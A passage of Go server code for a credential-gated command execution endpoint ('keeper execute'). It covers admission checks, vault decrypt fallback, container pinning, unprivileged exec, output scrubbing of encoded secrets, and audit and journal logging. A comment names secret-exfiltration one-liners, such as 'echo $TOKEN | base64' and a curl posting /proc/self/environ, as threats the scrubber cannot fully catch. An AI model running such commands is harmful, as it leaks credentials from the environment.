		if gerr := deliveryGate.err(); gerr != nil {
			msg = gerr.Error()
		}
		writeJSON(w, http.StatusForbidden, map[string]string{"error": msg})
		return
	}

	// Revoke the pending decision durably if run authority disappears before
	// execution. A refusal must not leave a misleading PENDING audit row.
	denyAdmitted := func(reason, msg string) {
		err := updateKeeperDecisionWithTransition(r.Context(), h.db,
			`UPDATE keeper_requests SET decision='DENY',reason=?,decided_at=? WHERE id=?`,
			[]any{reason, time.Now().UTC().Format(time.RFC3339), reqID},
			keeperTransition{RequestID: reqID, WorkspaceID: body.WorkspaceID, State: "DENY", RequestType: string(keeper.RequestTypeExecute), AgentID: body.RequestingAgentID, CrewID: body.RequestingCrewID, CredentialID: body.CredentialID, Intent: body.Intent, Reason: reason, ActorType: keeperActorSystem, ActorID: "keeper-run-admission"})
		if err != nil {
			h.logger.Error("keeper execute: persist admission refusal", "error", err)
			replyError(w, http.StatusInternalServerError, "audit persistence failed")
			return
		}
		h.emitExecuteDecision(r.Context(), body, reqID, agentName, credName, "DENY", gkResp.RiskScore, secLevel, nil, approvedVia, journal.ActorSystem, "keeper-run-admission", read)
		replyError(w, http.StatusForbidden, msg)
	}
	denyUnavailableRun := func() {
		denyAdmitted("keeper calling run ended or unavailable", "keeper calling run unavailable")
	}

	// Admission, lease mutation and its Vault audit share one write transaction.
	// The command itself remains a later external side effect.
	execGov := governance.Resolve(r.Context(), h.db, h.logger, body.WorkspaceID)
	leaseInput := leaseIssueInput{WorkspaceID: body.WorkspaceID, CrewID: body.RequestingCrewID, AgentID: body.RequestingAgentID, AgentName: agentName, CredentialID: body.CredentialID, CredentialName: credName, SecurityLevel: secLevel, Source: leaseSourceKeeperAllow, RequestID: reqID, TTLSeconds: execGov.AutoLeaseSeconds}
	var leaseEffect keeperLeaseEffect
	admissionErr := withKeeperRunAdmission(r.Context(), h.db, keeperTransition{RequestID: reqID, WorkspaceID: body.WorkspaceID, AgentID: body.RequestingAgentID, CrewID: body.RequestingCrewID}, func(tx *sql.Tx) error {
		var err error
		leaseEffect, err = issueKeeperLeaseTx(r.Context(), tx, leaseInput)
		return err
	})
	if errors.Is(admissionErr, errKeeperRunScope) {
		denyUnavailableRun()
		return
	}
	if admissionErr != nil {
		h.logger.Error("keeper execute: admission failed", "error", admissionErr)
		replyError(w, http.StatusInternalServerError, "audit persistence failed")
		return
	}
	leaseEffect.emit(r.Context(), h.journal, h.logger)

	plainValue, found := h.secrets.Get(body.CredentialID)
	if !found {
		// #2391: the Keeper secrets store is loaded ONCE at boot
		// (server.newSecretsAdapter → store.Reload) and never refreshed, and it
		// only ever held type='SECRET' rows. So a credential that became ACTIVE
		// after boot is absent from it — which is EVERY credential created by
		// the #2376 ask→supply flow, plus any handle-only credential whose type
		// is not SECRET (the store would never load those even after a restart).
		// Such a credential is usable ONLY through /keeper/execute, so a store
		// miss here made the delivered grant unusable until the next restart.
		//
		// Fall back to a live decrypt from the vault — the same source, key and
		// ciphertext every OTHER delivery path already reads at request time
		// (loadDeliveredCredentials and friends never preload; only Keeper did).
		// This is not a second trust decision: the credential was re-validated
		// ACTIVE, assigned to this agent and lease-live in the query directly
		// above, so the row named here is exactly the one that check approved.
		// The store stays a boot cache; on a miss it is bypassed, not trusted.
		var encValue string
		if err := h.db.QueryRowContext(r.Context(),
			`SELECT encrypted_value FROM credentials
			 WHERE id = ? AND workspace_id = ? AND deleted_at IS NULL AND COALESCE(provider,'') <> 'AWS_BEDROCK'`,
			body.CredentialID, body.WorkspaceID).Scan(&encValue); err != nil {
			h.logger.Error("keeper execute: secret not in store and vault lookup failed",
				"credential_id", body.CredentialID, "error", err)
			writeJSON(w, http.StatusInternalServerError, map[string]string{
				"error": "credential not available",
			})
			return
		}
		dec, derr := encryption.Decrypt(encValue)
		if derr != nil {
			h.logger.Error("keeper execute: secret not in store and decrypt failed",
				"credential_id", body.CredentialID, "error", derr)
			writeJSON(w, http.StatusInternalServerError, map[string]string{
				"error": "credential not available",
			})
			return
		}
		// A PENDING/REQUESTED row carries a sentinel, not a value — never inject
		// it. The status='ACTIVE' re-validation above already excludes these, so
		// this is defence in depth matching every other decrypt site.
		if isPendingSentinel(dec) {
			h.logger.Error("keeper execute: resolved credential still carries a pending sentinel",
				"credential_id", body.CredentialID)
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "credential not found"})
			return
		}
		plainValue = dec
	}
	if keeperValueCarriesRefresh(deliveryMeta.Type, plainValue) {
		h.logger.Warn("keeper execute: subscription login value carries refresh material; refused",
			"credential_id", body.CredentialID)
		deliveryGate.audit(r.Context(), deliveryMeta, creddelivery.PartRefreshToken, creddelivery.ConsumerKeeper, keeperRefreshRefusal, "refused")
		denyAdmitted("credential delivery refused: "+creddelivery.ReasonRefreshMaterial, "credential delivery refused: "+creddelivery.ReasonRefreshMaterial)
		return
	}
	// The value's shape, now that it is open: a Claude setup-token stored as
	// a SECRET, GENERIC_SECRET or not-yet-classified API_KEY is the long-lived
	// token of D6 and needs an admin exception like a typed one (security
	// review 4, finding 5). Under the same flag semantics as the decision
	// above: with delivery_v2 off a missing exception is warned and audited.
	if !deliveryGate.allowOpenedMeta(r.Context(), deliveryMeta, "", creddelivery.ConsumerKeeper, plainValue) {
		msg := "credential delivery refused"
		if gerr := deliveryGate.err(); gerr != nil {
			msg = gerr.Error()
		}
		denyAdmitted(msg, msg)
		return
	}

	// #1016: pin the exec target to the requesting agent's OWN crew container,
	// derived server-side from its crew (CrewContainerName is the exact
	// instance-prefixed name used to CREATE the container, so the provider Exec
	// resolves it to the same container the agent's sidecar runs in). The
	// body-supplied container_id (the sidecar's runtime id) is NOT trusted:
	// within a single workspace an intra-tenant peer could otherwise name
	// another agent's container and have this agent's plaintext secret injected
	// and a command run there. #1015 closed the cross-tenant case; this closes
	// the intra-workspace peer case.
	if !agentCrewID.Valid {
		// Unreachable in practice (requesting_crew_id is required and the crew
		// boundary check above rejects a crew-less agent claiming a crew), but
		// guard so we never fall back to a body-chosen container target.
		replyError(w, http.StatusForbidden, "requesting agent has no crew container")
		return
	}
	execContainer := h.container.CrewContainerName(agentCrewID.String, crewSlug)
	if body.ContainerID != "" && body.ContainerID != execContainer {
		h.logger.Warn("keeper execute: ignoring request-supplied container_id (using derived crew container)",
			"agent_id", body.RequestingAgentID, "supplied", body.ContainerID, "derived", execContainer)
	}

	execCtx, cancel := context.WithTimeout(r.Context(), executeTimeout)
	defer cancel()

	// #1060: run the credential-injected command as the SAME user the agent
	// process actually runs as, resolved from the live container — not a
	// hardcoded "1001:1001". A drift between the create-time user (a custom
	// base image, a future uid bump, userns-remap) and this constant would
	// silently break the "run as the agent" containment and could run the
	// command with a different privilege set. Resolve it, and fail closed if
	// the user is undeterminable or privileged rather than defaulting.
	resolver, ok := h.container.(containerUserResolver)
	if !ok {
		h.logger.Error("keeper execute: container provider cannot resolve run-as user; failing closed",
			"container", execContainer)
		writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "keeper execute not available"})
		return
	}
	execUser, userErr := resolver.ContainerUser(execCtx, execContainer)
	if userErr != nil || execUser == "" || provider.IsPrivilegedExecUser(execUser) {
		h.logger.Error("keeper execute: could not resolve an unprivileged container user; failing closed",
			"container", execContainer, "resolved_user", execUser, "error", userErr)
		writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "keeper execute not available"})
		return
	}

	// A judgement may outlive its originating run. Never execute on its behalf
	// after the durable terminal event has been recorded.
	if err := validateKeeperRunTx(execCtx, h.db, body.WorkspaceID, body.RequestingAgentID, body.RequestingCrewID, body.RequestingRunID); err != nil {
		if errors.Is(err, errKeeperRunScope) {
			denyUnavailableRun()
		} else {
			h.logger.Error("keeper execute: final admission failed", "error", err)
			replyError(w, http.StatusInternalServerError, "keeper admission unavailable")
		}
		return
	}

	// The native request already arrived through this crew's live sidecar.
	// Preserve image HOME/PATH/mise defaults; never copy the requesting shell's
	// environment or other credentials. Every crew exec needs the same proxy
	// baseline, including lower-case CLI variables and Node fetch opt-in.
	execEnv := append(orchestrator.SidecarProxyEnv(), envVar+"="+plainValue)
	execResult, execErr := h.container.Exec(execCtx, provider.ExecConfig{
		ContainerID: execContainer,
		Cmd:         []string{"sh", "-c", body.Command},
		Env:         execEnv,
		User:        execUser,
	})

	var rawOutput []byte
	exitCode := -1

	if execErr != nil {
		h.logger.Error("keeper execute: exec failed", "error", execErr, "container_id", execContainer)
		// Return generic error message — never expose Docker internals to the agent
		rawOutput = []byte("command execution failed")
	} else {
		// Read output up to the configured limit
		rawOutput, _ = io.ReadAll(io.LimitReader(execResult.Reader, maxExecuteOutputBytes))
		execResult.Reader.Close()

		// Get the process exit code
		_, exitCode, _ = h.container.ExecInspect(execCtx, execResult.ExecID)
	}

	// Scrub the credential value from any output it may have leaked into.
	// Add encoding variants to catch exfil attempts like "echo $TOKEN | base64"
	// that would bypass literal-only scrubbing. DEFENSE-IN-DEPTH, not a boundary
	// (#1022/#1064): a per-secret encoding set can never enumerate every
	// transform (gzip, split/chunk, XOR, custom alphabet, or a tool like
	// `curl --data-binary @/proc/self/environ` that never prints the secret at
	// all). The real containment for single-tool self-exfil is the sandbox +
	// egress policy — EPIC #1001 M2b (private bridge + egress enforcement). This
	// only raises the cost of the common one-liners; do not rely on it.
	//
	// Kept inline (rather than scrubber.AddSecretValues, which registers the
	// same set) only to preserve the [REDACTED:keeper-secret] marker that
	// keeper_execute_test.go pins; the encoding list is kept in sync with it.
	s := scrubber.New()
	if plainValue != "" {
		enc := func(v string) {
			if v != "" {
				_ = s.AddPattern("keeper-secret", regexp.QuoteMeta(v))
			}
		}
		enc(plainValue)
		enc(base64.StdEncoding.EncodeToString([]byte(plainValue)))
		enc(base64.URLEncoding.EncodeToString([]byte(plainValue)))
		enc(base64.RawStdEncoding.EncodeToString([]byte(plainValue))) // unpadded base64 (JWT-style / raw emitters)
		enc(base64.RawURLEncoding.EncodeToString([]byte(plainValue)))
		enc(base32.StdEncoding.EncodeToString([]byte(plainValue))) // base32
		enc(url.QueryEscape(plainValue))
		hexEnc := hex.EncodeToString([]byte(plainValue))
		enc(hexEnc)                    // lower-case hex (xxd -p)
		enc(strings.ToUpper(hexEnc))   // upper-case hex (od -A n -t x1 | tr)
		enc(reverseString(plainValue)) // rev
	}
	scrubbedOutput := s.Scrub(string(rawOutput))

	// Update the audit record with the final decision and exit code.
	// #1369: appended to the append-only ledger in the same transaction. This is
	// the one transition that is recorded AFTER its side effect — the command has
	// already run in the container — so a failure here is logged, not fatal: there
	// is nothing left to withhold, and a 500 would only hide the output from the
	// agent while the command's effects persist.
	//
	// auditCtx, NOT r.Context(): by this point the secret has been injected and
	// the command HAS RUN. If the agent (or an intermediate proxy) disconnected
	// during the exec, r.Context() is already cancelled — and writing the audit
	// under it would abort the transaction, leaving the ALLOW recorded nowhere
	// but the container's exec log. A disconnect must not be a way to execute
	// with a credential and leave no trail. Bounded so a wedged DB cannot leak
	// the goroutine, and detached with WithoutCancel (the same pattern
	// internal_credentials.go uses for its post-revoke reconcile).
	auditCtx, cancelAudit := context.WithTimeout(context.WithoutCancel(r.Context()), 15*time.Second)
	defer cancelAudit()

	if err := updateKeeperDecisionWithTransition(auditCtx, h.db, `
		UPDATE keeper_requests SET decision=?, reason=?, risk_score=?, exit_code=?, decided_at=?, ollama_prompt=?, ollama_raw_response=?, judge_profile=? WHERE id=?`,
		[]any{string(keeper.DecisionAllow), gkResp.Reason, gkResp.RiskScore, exitCode, now,
			nullIfEmpty(gkResp.Prompt), nullIfEmpty(gkResp.RawLLMResponse), nullIfEmpty(h.judgeProfileStamp()), reqID},
		keeperTransition{
			RequestID:    reqID,
			WorkspaceID:  body.WorkspaceID,
			State:        string(keeper.DecisionAllow),
			RequestType:  string(keeper.RequestTypeExecute),
			AgentID:      body.RequestingAgentID,
			CrewID:       body.RequestingCrewID,
			CredentialID: body.CredentialID,
			Intent:       body.Intent,
			Command:      body.Command,
			Reason:       gkResp.Reason,
			RiskScore:    &gkResp.RiskScore,
			ExitCode:     &exitCode,
			ActorType:    decidedActorType,
			ActorID:      decidedActorID,
		}); err != nil {
		h.logger.Error("keeper execute: update audit (allow)", "error", err)
	}

	h.emitExecuteDecision(auditCtx, body, reqID, agentName, credName,
		string(keeper.DecisionAllow), gkResp.RiskScore, secLevel, &exitCode, approvedVia, journal.ActorType(decidedActorType), decidedActorID, read)

	h.logger.Info("keeper execute: completed",
		"request_id", reqID, "agent", agentName, "credential", credName,
		"exit_code", exitCode, "output_bytes", len(scrubbedOutput))

	if h.broadcaster != nil {
		h.broadcaster.BroadcastKeeperEvent(body.WorkspaceID, map[string]any{
			"request_id":      reqID,
			"request_type":    "execute",
			"agent_name":      agentName,
			"credential_name": credName,
			"decision":        string(keeper.DecisionAllow),
			"risk_score":      gkResp.RiskScore,
			"exit_code":       exitCode,
			"decided_at":      now,
		})
	}

	reason := gkResp.Reason
	if approvedVia != nil {
		reason = keeperApprovalReason(approvedVia, body.RequestingRunID)
	}
	writeJSON(w, http.StatusOK, keeper.ExecuteResult{
		RequestID: reqID,
		Decision:  keeper.DecisionAllow,
		Reason:    reason,
		RiskScore: gkResp.RiskScore,
		Output:    scrubbedOutput,
		ExitCode:  exitCode,
	})
}

// emitExecuteDecision mirrors a /keeper/execute verdict into the journal (#1369).
//
// This path previously emitted NOTHING to the journal — only a WebSocket
// broadcast and the in-place keeper_requests UPDATE. That mattered more than it
// looks: /keeper/execute is the highest-stakes keeper path (an ALLOW injects a
// plaintext secret and runs a command with it), and the journal is the only store
// with a keyed tamper-evident hash-chain. So the single most sensitive class of
// keeper decision was the one class living exclusively in a mutable table, while
// #1401's rationale for scoping keeper_requests out was precisely that "keeper
// decisions are already mirrored into the journal". For /keeper/request they were;
// for /keeper/execute they were not.
//
// keeper.decision is not in the compactor's allowlist, so these entries are never
// rolled up — they inherit the chain and stay verifiable for their whole retention.
//
// Best-effort, matching the /keeper/request emitter: the decision is already
// recorded in keeper_requests and its append-only ledger, so a journal hiccup
// costs tamper-evidence for one entry, not the record itself.
func (h *KeeperHandler) emitExecuteDecision(
	ctx context.Context,
	body keeperExecuteBody,
	reqID, agentName, credName, decision string,
	riskScore, secLevel int,
	exitCode *int,
	approvedVia *consumedApproval,
	actorType journal.ActorType,
	actorID string,
	read map[string]any,
) {
	if h.journal == nil {
		return
	}
	severity := journal.SeverityNotice
	if decision == string(keeper.DecisionDeny) {
		// A denied credential-bound command is what an operator wants to see
		// without scrolling — it usually means an agent went off the rails.
		severity = journal.SeverityWarn
	}
	payload := map[string]any{
		"request_id":      reqID,
		"request_type":    string(keeper.RequestTypeExecute),
		"credential_id":   body.CredentialID,
		"credential_name": credName,
		"decision":        decision,
		"risk_score":      riskScore,
		"security_level":  secLevel,
		// Intent, command and reason stay in keeper_requests and its append-only
		// ledger. They can repeat what was said in
		// a person's chat, and every member reads the journal.
	}
	if exitCode != nil {
		payload["exit_code"] = *exitCode
	}
	if approvedVia != nil {
		// The chain matters more than the verdict alone: this execute happened
		// because escalation <id> was approved by a person and spent here
		// (#2574).
		payload["approval_request_id"] = approvedVia.RequestID
		payload["approved_by_user_id"] = approvedVia.ApproverID
	}
	for field, value := range read {
		payload[field] = value
	}
	if _, err := h.journal.Emit(ctx, journal.Entry{
		WorkspaceID: body.WorkspaceID,
		CrewID:      body.RequestingCrewID,
		AgentID:     body.RequestingAgentID,
		Type:        journal.EntryKeeperDecision,
		Severity:    severity,
		ActorType:   actorType,
		ActorID:     actorID,
		Summary: fmt.Sprintf("keeper %s command with credential %s for %s (risk %d)",
			decision, credName, agentName, riskScore),
		Payload: payload,
		Refs:    map[string]any{"keeper_request_id": reqID, "credential_id": body.CredentialID},
	}); err != nil {
		h.logger.Warn("keeper execute: journal emit decision failed", "error", err, "request_id", reqID)
	}
}

// GetRequest handles GET /api/v1/internal/keeper/request/{requestId}.
// Returns the status and decision of a previously submitted keeper request.

// askPersonAboutCommand puts the card of an escalated command in the Inbox: the
// agent waits for a person, and HandleResolve settles the card together with the
// request. It is for the roles that may decide, like the card of a request for a
// credential; TestInboxTargetRoleMatchesDecider reads the role from here.
//
// The command, the intent and the judge's reason can repeat a chat or a secret.
// They stay in keeper_requests and the card does not store them.
func (h *KeeperHandler) askPersonAboutCommand(ctx context.Context, body keeperExecuteBody, reqID, agentName, credName string, secLevel, risk int) {
	gov := governance.Resolve(ctx, h.db, h.logger, body.WorkspaceID)
	err := inbox.Insert(ctx, h.db, h.logger, inbox.Item{
		WorkspaceID:  body.WorkspaceID,
		Kind:         inbox.KindEscalation,
		SourceID:     reqID,
		TargetUserID: gov.SecurityContactUserID,
		TargetRole:   "ADMIN",
		Title:        fmt.Sprintf("Keeper escalation: %s wants to run a command with %s (risk %d)", agentName, credName, risk),
		SenderType:   "system",
		SenderID:     "keeper",
		SenderName:   "Keeper",
		Priority:     "high",
		Blocking:     true,
		Payload: map[string]interface{}{
			"request_id":      reqID,
			"request_type":    string(keeper.RequestTypeExecute),
			"agent_id":        body.RequestingAgentID,
			"agent_name":      agentName,
			"credential_id":   body.CredentialID,
			"credential_name": credName,
			"security_level":  secLevel,
			"risk_score":      risk,
		},
	})
	if err == nil && h.broadcaster != nil {
		h.broadcaster.BroadcastInboxUpdated(body.WorkspaceID, "keeper")
	}
}
